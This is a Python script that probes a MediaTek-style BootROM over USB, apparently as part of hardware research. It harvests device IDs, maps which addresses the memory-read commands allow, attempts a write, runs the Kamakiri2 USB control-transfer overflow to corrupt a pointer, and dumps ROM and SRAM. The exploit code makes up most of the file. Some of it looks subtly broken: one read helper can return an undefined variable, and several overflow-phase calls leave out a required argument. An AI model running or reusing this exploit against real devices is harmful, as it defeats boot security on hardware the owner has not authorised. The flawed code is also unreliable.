"""Probe 13 - single-session BROM sweep, corrected framing.

p12 desynced because it treated every command as an echo. The BROM answers
0xFF with its version byte instead of echoing it, and 0xFB echoes with no
payload. Per-command framing (confirmed by p07):

    0xFF  write, read 1              -> version byte, no echo
    0xFE  write, read 1              -> echo (0xFE == BROM)
    0xFB  write, read 1              -> echo only
    0xFD  echo, read 4               -> hw code + hw ver
    0xFC  echo, read 8               -> subcode / hw ver / sw ver / status
    0xD8  echo, read 6               -> target config + status
    0xE1  echo, len4, body, status2  -> ME_ID
    0xE7  echo, len4, body, status2  -> SOC_ID
    0xDD  echo, len4, body           -> debug log
    0xDF  echo, len4, body, trailer  -> new log
    0xE8  echo, then a length-prefixed or raw blob (undocumented)
    0xE5  echo, echo dword, status2  (the dword is echoed back)

Phase 2 maps the memory gate, phase 3 tries the Kamakiri2 pointer corruption
with the over-long GET_LINE_CODING as the very first CDC traffic, phase 4
dumps whatever reads.
"""
import json
import struct
import sys
import time

from brom_usb import Log, Port, hx, release

log = Log("p13_sweep2")
res = {}
P = None
DEV = None


def save():
    with open("p13_result.json", "w") as f:
        json.dump(res, f, indent=2)


def connect(max_wait=900):
    from brom_usb import handshake, wait_device
    import usb.util
    for attempt in range(1, max_wait):
        time.sleep(25.0)
        dev = wait_device(timeout=8, log=log)
        if dev is None:
            log(f"  device not present (attempt {attempt})")
            continue
        try:
            usb.util.claim_interface(dev, 1)
        except Exception:
            pass
        try:
            dev.ctrl_transfer(0x21, 0x20, 0, 0, bytes([0x00, 0x60, 0x24, 0x00, 0x00, 0x00, 0x08]), timeout=500)
            dev.ctrl_transfer(0x21, 0x22, 0x03, 0, b"", timeout=500)
        except Exception:
            pass
        if handshake(dev, log=log, tries=6):
            log(f"session up (attempt {attempt})")
            return Port(dev, log)
        log(f"  handshake refused (attempt {attempt})")
        release(dev)
    return None


def echo(data):
    if isinstance(data, int):
        data = bytes([data])
    P.write(data)
    back = P.read(len(data))
    if back != data:
        log(f"  echo mismatch sent={data.hex()} got={back.hex()}")
    return back == data


def raw1(cmd, name):
    """Command that answers with a single byte and no echo."""
    P.write(bytes([cmd]))
    d = P.read(1, timeout=2000)
    log(f"{name}: {len(d)} bytes: {hx(d, 16)}")
    res[name] = d.hex()
    return d


def fixed(cmd, n, name):
    if not echo(cmd):
        log(f"{name}: no echo")
        res[name] = None
        return b""
    d = P.read(n, timeout=2500)
    log(f"{name}: {len(d)} bytes: {hx(d, 96)}")
    res[name] = d.hex()
    return d


def lenpref(cmd, name, maxlen=0x100000, trailer=False):
    if not echo(cmd):
        log(f"{name}: no echo")
        res[name] = None
        return b""
    ln = P.read(4, timeout=2500)
    if len(ln) != 4:
        log(f"{name}: bad length field {hx(ln, 8)}")
        res[name] = None
        return b""
    n = int.from_bytes(ln, "big")
    log(f"{name}: announced length {n}")
    res[name + "_len"] = n
    if not (0 < n <= maxlen):
        P.drain(300)
        return b""
    body = b""
    t0 = time.time()
    while len(body) < n and time.time() - t0 < 6:
        body += P.read(n - len(body), timeout=1000)
    log(f"{name}: {len(body)} bytes: {hx(body, 256)}")
    if body:
        log(f"{name} text:\n{''.join(chr(c) if 32 <= c < 127 else '.' for c in body)[:1200]}")
    res[name] = body.hex()
    with open(f"{name}.bin", "wb") as f:
        f.write(body)
    if trailer:
        st = P.read(2, timeout=1000)
        log(f"{name} trailer: {st.hex()}")
        res[name + "_trailer"] = st.hex()
    return body


def da(mode, addr, length, data=None):
    if not echo(0xDA):
        return None, b""
    echo(struct.pack(">I", mode))
    echo(struct.pack(">I", addr))
    echo(struct.pack(">I", length))
    if mode in (0, 2):
        st = P.read(2)
        if st == b"\x00\x00":
            out = b""
            t0 = time.time()
            while len(out) < length and time.time() - t0 < 4:
                out += P.read(length - len(out), timeout=1000)
            P.read(2)
            return st, out
        P.drain(200)
        return st, b""
    st = P.read(2)
    if st == b"\x00\x00":
        P.write((data or b"\x00")[:length])
        P.read(2)
        return st, b""
    P.drain(200)
    return st, b""


def read32(addr, dwords=4):
    if not echo(0xD1):
        return None, b""
    echo(struct.pack(">I", addr))
    echo(struct.pack(">I", dwords))
    st = P.read(2)
    if st == b"\x00\x00":
        out = P.read(dwords * 4, timeout=2000)
        P.read(2)
        return st, out
    P.drain(200)
    return st, out


def show(tag, st, data):
    v = int.from_bytes(st, "big") if st and len(st) == 2 else None
    log(f"{tag:<42} status={st.hex() if st else None} ({hex(v) if v is not None else '?'})"
        f" data={hx(data, 48) if data else ''}")


P = connect()
if P is None:
    log("no BROM session")
    sys.exit(1)
DEV = P.dev

try:
    log("\n########## PHASE 1 - read-only harvest ##########")
    raw1(0xFF, "brom_version")
    raw1(0xFE, "bl_ver")
    fixed(0xFD, 4, "hw_code")
    fixed(0xFC, 8, "hw_sw_ver")
    raw1(0xFB, "pl_cap")
    fixed(0xD8, 6, "target_config")
    lenpref(0xE1, "me_id", trailer=True)
    lenpref(0xE7, "soc_id", trailer=True)
    lenpref(0xDD, "brom_log_dd")
    lenpref(0xDF, "brom_log_df", trailer=True)

    log("\n### 0xE8 - undocumented, mtkclient says it returns the 0x100A00 cert")
    for attempt in range(3):
        if not echo(0xE8):
            log(f"0xE8 attempt {attempt}: no echo")
            P.drain(300)
            continue
        head = P.read(8, timeout=2000)
        log(f"0xE8 attempt {attempt}: {len(head)} bytes: {hx(head, 32)}")
        if len(head) == 4:
            n = int.from_bytes(head, "big")
            log(f"0xE8 attempt {attempt}: looks like a length {n}")
            if 0 < n <= 0x10000:
                body = P.read(n, timeout=3000)
                log(f"0xE8 attempt {attempt} body: {len(body)} bytes: {hx(body, 96)}")
                res[f"e8_{attempt}"] = body.hex()
                with open(f"e8_{attempt}.bin", "wb") as f:
                    f.write(body)
                continue
        blob = P.read(0x200, timeout=1500)
        log(f"0xE8 attempt {attempt} blob: {len(blob)} bytes: {hx(blob, 128)}")
        res[f"e8_{attempt}"] = (head + blob).hex()
        P.drain(300)

    log("\n### undocumented 0xE4 / 0xE5 / 0xE6 / 0xE9 / 0xEA")
    for cmd in (0xE4, 0xE6, 0xE9, 0xEA):
        if not echo(cmd):
            log(f"cmd {cmd:#x}: no echo")
            P.drain(300)
            continue
        d = P.read(0x40, timeout=1500)
        log(f"cmd {cmd:#x}: {len(d)} bytes: {hx(d, 64)}")
        res[f"cmd_{cmd:02x}"] = d.hex()
        P.drain(300)
    if echo(0xE5):
        echo(struct.pack(">I", 0x11223344))
        d = P.read(0x20, timeout=1500)
        log(f"cmd 0xe5 (with dword): {len(d)} bytes: {hx(d, 64)}")
        res["cmd_e5"] = d.hex()
        P.drain(300)
    save()

    log("\n########## PHASE 2 - memory gate map ##########")
    for addr in (0x0, 0x4, 0x10, 0x20, 0x100, 0x1000, 0x10000, 0x100A00,
                 0x1000D000, 0x1C007000, 0x200000, 0x2000000, 0x2005E60,
                 0x2005E80, 0x40000000, 0x80000000):
        show(f"0xDA mode0 {addr:#010x}", *da(0, addr, 0x10))
    log("")
    for addr in (0x0, 0x10000, 0x2000000):
        for length in (0x4, 0x10, 0x20, 0x40, 0x100, 0x1000, 0x10000):
            show(f"0xDA mode0 {addr:#010x} len={length:#x}", *da(0, addr, length))
    log("")
    for addr in (0x0, 0x10000, 0x100A00, 0x1C007050, 0x2000000,
                 0x2005E60, 0x2005E64, 0x2005E80, 0x2005E84):
        show(f"READ32 {addr:#010x}", *read32(addr, 4))
    log("")
    show("0xDA mode3 write 4B @0", *da(3, 0, 4, b"\xde\xad\xbe\xef"))
    show("0xDA mode2 read 4B @0", *da(2, 0, 4))
    show("0xDA mode0 16B @0 after", *da(0, 0, 0x10))
    save()

    log("\n########## PHASE 3 - Kamakiri2 pointer corruption ##########")
    linecode = None
    try:
        linecode = DEV.ctrl_transfer(0xA1, 0x25, 0, 0, 8, timeout=800)
        log(f"  over-long GET_LINE_CODING(8) -> {hx(bytes(linecode), 32)}")
    except Exception as e:
        log(f"  over-long GET_LINE_CODING failed: {repr(e)}")

    if linecode:
        for target in (0x02000000, 0x1000D000, 0x100A00, 0x02005E80):
            log(f"\n### overflow with target {target:#x}")
            try:
                DEV.ctrl_transfer(0x21, 0x20, 0, 0,
                                  bytes(linecode) + struct.pack("<I", target), timeout=800)
            except Exception as e:
                log(f"  SET_LINE_CODING overflow: {repr(e)}")
            try:
                DEV.ctrl_transfer(0x80, 0x06, 0x02FF, 0, 9, timeout=800)
            except Exception as e:
                log(f"  GET_DESCRIPTOR: {repr(e)}")
            for a in (0x0, 0x40, 0x10000, 0x2000000):
                show(f"0xDA {a:#x} after overflow", *da(0, a))
            show("READ32 0x02000000 after overflow", *read32(0x02000000))
            alive = echo(0xFD) and len(P.read(4)) == 4
            log(f"  pipe alive: {alive}")
            if not alive:
                log("  pipe dead, stopping overflow loop")
                break

    log("\n########## PHASE 4 - dump whatever reads ##########")
    for addr, length, name in ((0x0, 0x20, "p13_brom_rom.bin"),
                               (0x02000000, 0x1000, "p13_brom_sram.bin")):
        st, data = da(0, addr, length)
        if data:
            with open(name, "wb") as f:
                f.write(data)
            log(f"dumped {name}: {len(data)} bytes: {hx(data, 64)}")
        else:
            log(f"no read at {addr:#x} ({st.hex() if st else None})")
    alive = echo(0xFD) and len(P.read(4)) == 4
    log(f"final pipe alive: {alive}")
    res["alive_final"] = alive
except Exception as e:
    log("aborted:", repr(e))
finally:
    save()
    release(P.dev)
    log("result: p13_result.json   log:", log.path)
